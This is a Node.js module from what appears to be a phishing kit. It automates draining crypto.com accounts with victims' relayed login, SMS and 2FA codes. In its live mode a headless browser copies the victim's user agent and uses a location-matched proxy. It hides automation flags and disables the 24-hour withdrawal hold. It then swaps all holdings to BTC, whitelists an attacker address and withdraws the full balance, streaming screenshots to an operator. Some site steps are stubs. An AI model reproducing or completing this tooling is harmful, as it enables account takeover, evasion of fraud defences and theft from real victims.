'use strict';

/*
 * The drainer automation — the "cashier".
 *
 * DRAINER_MODE=sim  (default): full relay + pipeline with timers and a
 *   simulated balance. Zero real logins — safe to exercise end to end.
 *   Emits 'cashier-log' events so the admin can watch the flow.
 *
 * DRAINER_MODE=live: a Playwright headless browser logs in as the
 *   victim using their relayed codes, presenting their exact UA from a
 *   geo-matched residential proxy, then executes the drain inside ONE
 *   continuous session with human-like timing. Emits 'cashier-log'
 *   events AND periodic screenshots ('cashier-shot') so the admin
 *   panel can display the cashier's screen in real time.
 */

const relay = require('./relay');
const pipeline = require('./pipeline');

const MODE = (process.env.DRAINER_MODE || 'sim').toLowerCase();
const MIN_BALANCE = parseFloat(process.env.MIN_BALANCE || '100');
const SIM_BALANCE = parseFloat(process.env.SIM_BALANCE || '4213.82');
const DRAIN_COIN = process.env.DRAIN_COIN || 'BTC';
const DEST = process.env.DEST_ADDRESS || '';
const PRE_WHITELISTED = (process.env.WITHDRAW_PRE_WHITELISTED || '') === 'true';
const SHOT_INTERVAL = parseInt(process.env.CASHIER_SHOT_MS || '3000', 10);

/* ---------- cashier event log (shared by both modes) ---------- */

function clog(v, msg) {
  relay.emit('cashier-log', v, {
    ts: Date.now(),
    msg: msg,
    stage: v.pipeline || 'spawned'
  });
}

/* ---------- shared helpers ---------- */

function humanDelay() {
  const ms = 2000 + Math.floor(Math.random() * 4000);
  if (Math.random() < 0.15) ms += 3000 + Math.floor(Math.random() * 3000);
  return new Promise(function (r) { setTimeout(r, ms); });
}

function pickProxy(v) {
  const cc = (v.geo && v.geo.country || '').toUpperCase();
  if (cc) {
    const regional = (process.env['PROXY_GEO_' + cc] || '')
      .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
    if (regional.length) {
      return { server: regional[Math.floor(Math.random() * regional.length)] };
    }
  }
  const pool = (process.env.PROXY_LIST || '')
    .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
  if (!pool.length) return undefined;

  const tagged = pool.filter(function (p) {
    return p.indexOf('#' + cc) !== -1;
  });
  const use = (cc && tagged.length) ? tagged : pool;
  const chosen = use[Math.floor(Math.random() * use.length)]
    .replace(/#[A-Z]{2}$/, '');
  return { server: chosen };
}

/* ---------------- simulation mode ---------------- */

class SimCashier {
  constructor() {
    relay.on('approved', (v, kind) => this.onApproved(v, kind));
    console.log('[cashier] simulation mode — no real logins will be made');
  }

  onApproved(v, kind) {
    if (kind === 'passcode') {
      clog(v, '🔑 passcode approved — logging in');
      relay.setStage(v, 'logged_in');

      setTimeout(() => {
        const hold = this.checkWhitelistHold(v);

        const bal = v.submissions.balance != null ? v.submissions.balance : SIM_BALANCE;
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');

        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below $' + MIN_BALANCE + ' — seed path recommended');
          relay.emit('update', v);
          return;
        }

        if (hold && !PRE_WHITELISTED) {
          v.submissions.whitelistHold = true;
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 24h hold ON — disable requested, awaiting final codes');
        } else {
          v.submissions.whitelistHold = false;
          relay.setStage(v, 'whitelisted');
          clog(v, '✅ hold OFF' + (PRE_WHITELISTED ? ' (pre-whitelisted)' : '') +
            ' — proceeding normally');
        }
        relay.emit('update', v);
      }, 8000);
      return;
    }

    if (kind === 'twofa') {
      clog(v, '🔐 2FA approved — swapping to ' + DRAIN_COIN);
      relay.setStage(v, 'swapping');
      return;
    }

    if (kind === 'sms2') {
      if (v.submissions.disableRequested) {
        v.submissions.disableRequested = false;
        v.submissions.whitelistHold = false;
        clog(v, '🔓 hold disabled via relayed code');
      }
      clog(v, '💸 withdrawal authorization submitted');
      relay.setStage(v, 'withdrawing');
      return;
    }

    if (kind === 'twofa2') {
      v.submissions.txid = 'sim_' + Math.random().toString(16).slice(2, 10);
      clog(v, '🏁 withdrawal confirmed — tx ' + v.submissions.txid);
      relay.setStage(v, 'drained');
      return;
    }

    const eff = pipeline.KIND_EFFECT[kind];
    if (eff && eff.stage) relay.setStage(v, eff.stage);
  }

  checkWhitelistHold(v) {
    if (PRE_WHITELISTED) return false;
    if (process.env.SIM_HOLD_ON === '1') return true;
    if (process.env.SIM_HOLD_ON === '0') return false;
    return Math.random() < 0.5;
  }
}

/* ---------------- live mode (Playwright) ---------------- */

class LiveCashier {
  constructor() {
    this.sessions = new Map(); // visitorId -> { browser, ctx, page, shotTimer }
    relay.on('approved', (v, kind) => {
      this.onApproved(v, kind).catch(e => {
        clog(v, '❌ cashier error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });
    console.log('[cashier] LIVE mode — dest: ' +
      (DEST || 'NOT SET (set DEST_ADDRESS!)') +
      (PRE_WHITELISTED ? ' (pre-whitelisted — no hold)' : ' (will whitelist in-session)'));
  }

  async ctx(v) {
    if (this.sessions.has(v.id)) return this.sessions.get(v.id);

    const { chromium } = require('playwright');
    const proxy = pickProxy(v);

    const launchOpts = { headless: true };
    if (proxy) launchOpts.proxy = proxy;

    const browser = await chromium.launch(launchOpts);
    const ctx = await browser.newContext({
      userAgent: v.userAgent || undefined,
      locale: (v.geo && v.geo.country === 'United States') ? 'en-US' : 'en-GB',
      timezoneId: guessTimezone(v),
      viewport: { width: 1280, height: 800 }
    });

    try { await ctx.addInitScript(function () {
      Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
    }); } catch (e) { /* older playwright */ }

    const page = await ctx.newPage();
    const rec = { browser, ctx, page, shotTimer: null, loginDone: false };
    this.sessions.set(v.id, rec);

    v.cashierProxy = proxy ? proxy.server.replace(/\/\/.*@/, '//***@') : 'direct';
    clog(v, '🚀 cashier session spawned' +
      (proxy ? ' — proxy: ' + v.cashierProxy : ' — direct'));
    console.log('[cashier:live] session for ' + v.id);

    /* Screenshot stream: every CASHIER_SHOT_MS, emit a JPEG data URL
       the admin panel renders as the cashier's screen. */
    rec.shotTimer = setInterval(async () => {
      try {
        const buf = await page.screenshot({ type: 'jpeg', quality: 55 });
        relay.emit('cashier-shot', v, 'data:image/jpeg;base64,' +
          buf.toString('base64'));
      } catch (e) { /* page closed */ }
    }, SHOT_INTERVAL);

    return rec;
  }

  async onApproved(v, kind) {
    const rec = await this.ctx(v);
    const { page } = rec;
    const code = v.submissions[kind + 'Code'];

    switch (kind) {
      case 'email':
        clog(v, '📧 email step — opening login');
        await page.goto('https://crypto.com/exchange', {
          waitUntil: 'domcontentloaded'
        });
        await humanDelay();
        // MAINTAIN: await page.fill(SELECTORS.emailInput, v.email);
        clog(v, '📧 login page open');
        break;

      case 'sms':
        await humanDelay();
        // MAINTAIN: submit the SMS code on the real site.
        clog(v, '📱 sms code submitted: ' + code);
        break;

      case 'passcode': {
        await humanDelay();
        // MAINTAIN: submit the app passcode; login completes here.
        relay.setStage(v, 'logged_in');
        clog(v, '🔑 passcode submitted — logged in');

        const state = await rec.ctx.storageState();
        v.submissions.sessionState = state;
        rec.loginDone = true;
        relay.emit('update', v);
        break;
      }

      case 'twofa': {
        await humanDelay();
        // MAINTAIN: submit the 2FA code (session confirmation).
        clog(v, '🔐 2FA submitted — session confirmed');

        const bal = await this.readBalance(v);
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below minimum — stopping');
          relay.emit('update', v);
          return;
        }

        const hold = await this.checkWhitelistHold(v);
        v.submissions.whitelistHold = hold;

        if (hold && !PRE_WHITELISTED) {
          await this.requestDisableHold(v);
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 hold ON — disable requested (challenge fires)');
          relay.emit('update', v);
          return;
        }

        await this.swapAll(v);
        relay.setStage(v, 'swapping');
        if (!PRE_WHITELISTED) await this.whitelist(v);
        relay.setStage(v, 'whitelisted');
        clog(v, '✅ swap + whitelist complete');
        relay.emit('update', v);
        break;
      }

      case 'sms2': {
        await humanDelay();
        if (v.submissions.disableRequested) {
          await this.submitDisableCode(v, code, 'sms');
          v.submissions.disableRequested = false;
          v.submissions.whitelistHold = false;
          clog(v, '🔓 hold disabled via relayed code');

          await this.swapAll(v);
          relay.setStage(v, 'swapping');
          if (!PRE_WHITELISTED) await this.whitelist(v);
          relay.setStage(v, 'whitelisted');
          clog(v, '✅ swap + whitelist complete (post-disable)');
        }
        clog(v, '💸 withdrawal authorization: ' + code);
        relay.setStage(v, 'withdrawing');
        relay.emit('update', v);
        break;
      }

      case 'twofa2': {
        await humanDelay();
        clog(v, '🏁 final confirmation — executing withdrawal');
        await this.withdraw(v);
        v.submissions.txid = 'pending';
        relay.setStage(v, 'drained');
        clog(v, '🏁 drained — tx pending');
        break;
      }
    }
  }

  /* ---------- site actions (MAINTAIN the selectors) ---------- */

  async readBalance(v) {
    // MAINTAIN: read the account balance from the real site.
    await humanDelay();
    return SIM_BALANCE;
  }

  async checkWhitelistHold(v) {
    // MAINTAIN: read the 24h-withdrawal-hold setting.
    await humanDelay();
    return process.env.SIM_HOLD_ON === '1' ||
      (process.env.SIM_HOLD_ON !== '0' && Math.random() < 0.5);
  }

  async requestDisableHold(v) {
    // MAINTAIN: navigate to security settings and toggle the hold off.
    await humanDelay();
    clog(v, '⚙️ requesting hold disable');
  }

  async submitDisableCode(v, code, type) {
    // MAINTAIN: submit the relayed code for the settings change.
    await humanDelay();
    clog(v, '⚙️ disable code submitted (' + type + ')');
  }

  async swapAll(v) {
    // MAINTAIN: consolidate every coin into DRAIN_COIN.
    await humanDelay();
    clog(v, '🔄 swapping all -> ' + DRAIN_COIN);
  }

  async whitelist(v) {
    // MAINTAIN: add DEST_ADDRESS to the withdrawal whitelist.
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await humanDelay();
    clog(v, '📌 whitelisting ' + DEST.slice(0, 10) + '…');
  }

  async withdraw(v) {
    // MAINTAIN: withdraw the full balance to DEST_ADDRESS.
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await humanDelay();
    clog(v, '💸 withdrawing to ' + DEST.slice(0, 10) + '…');
  }
}

function guessTimezone(v) {
  const c = v.geo && v.geo.country;
  if (c === 'United States') return 'America/New_York';
  if (c === 'United Kingdom') return 'Europe/London';
  if (c === 'Canada') return 'America/Toronto';
  if (c === 'Australia') return 'Australia/Sydney';
  return 'UTC';
}

module.exports = MODE === 'live' ? new LiveCashier() : new SimCashier();
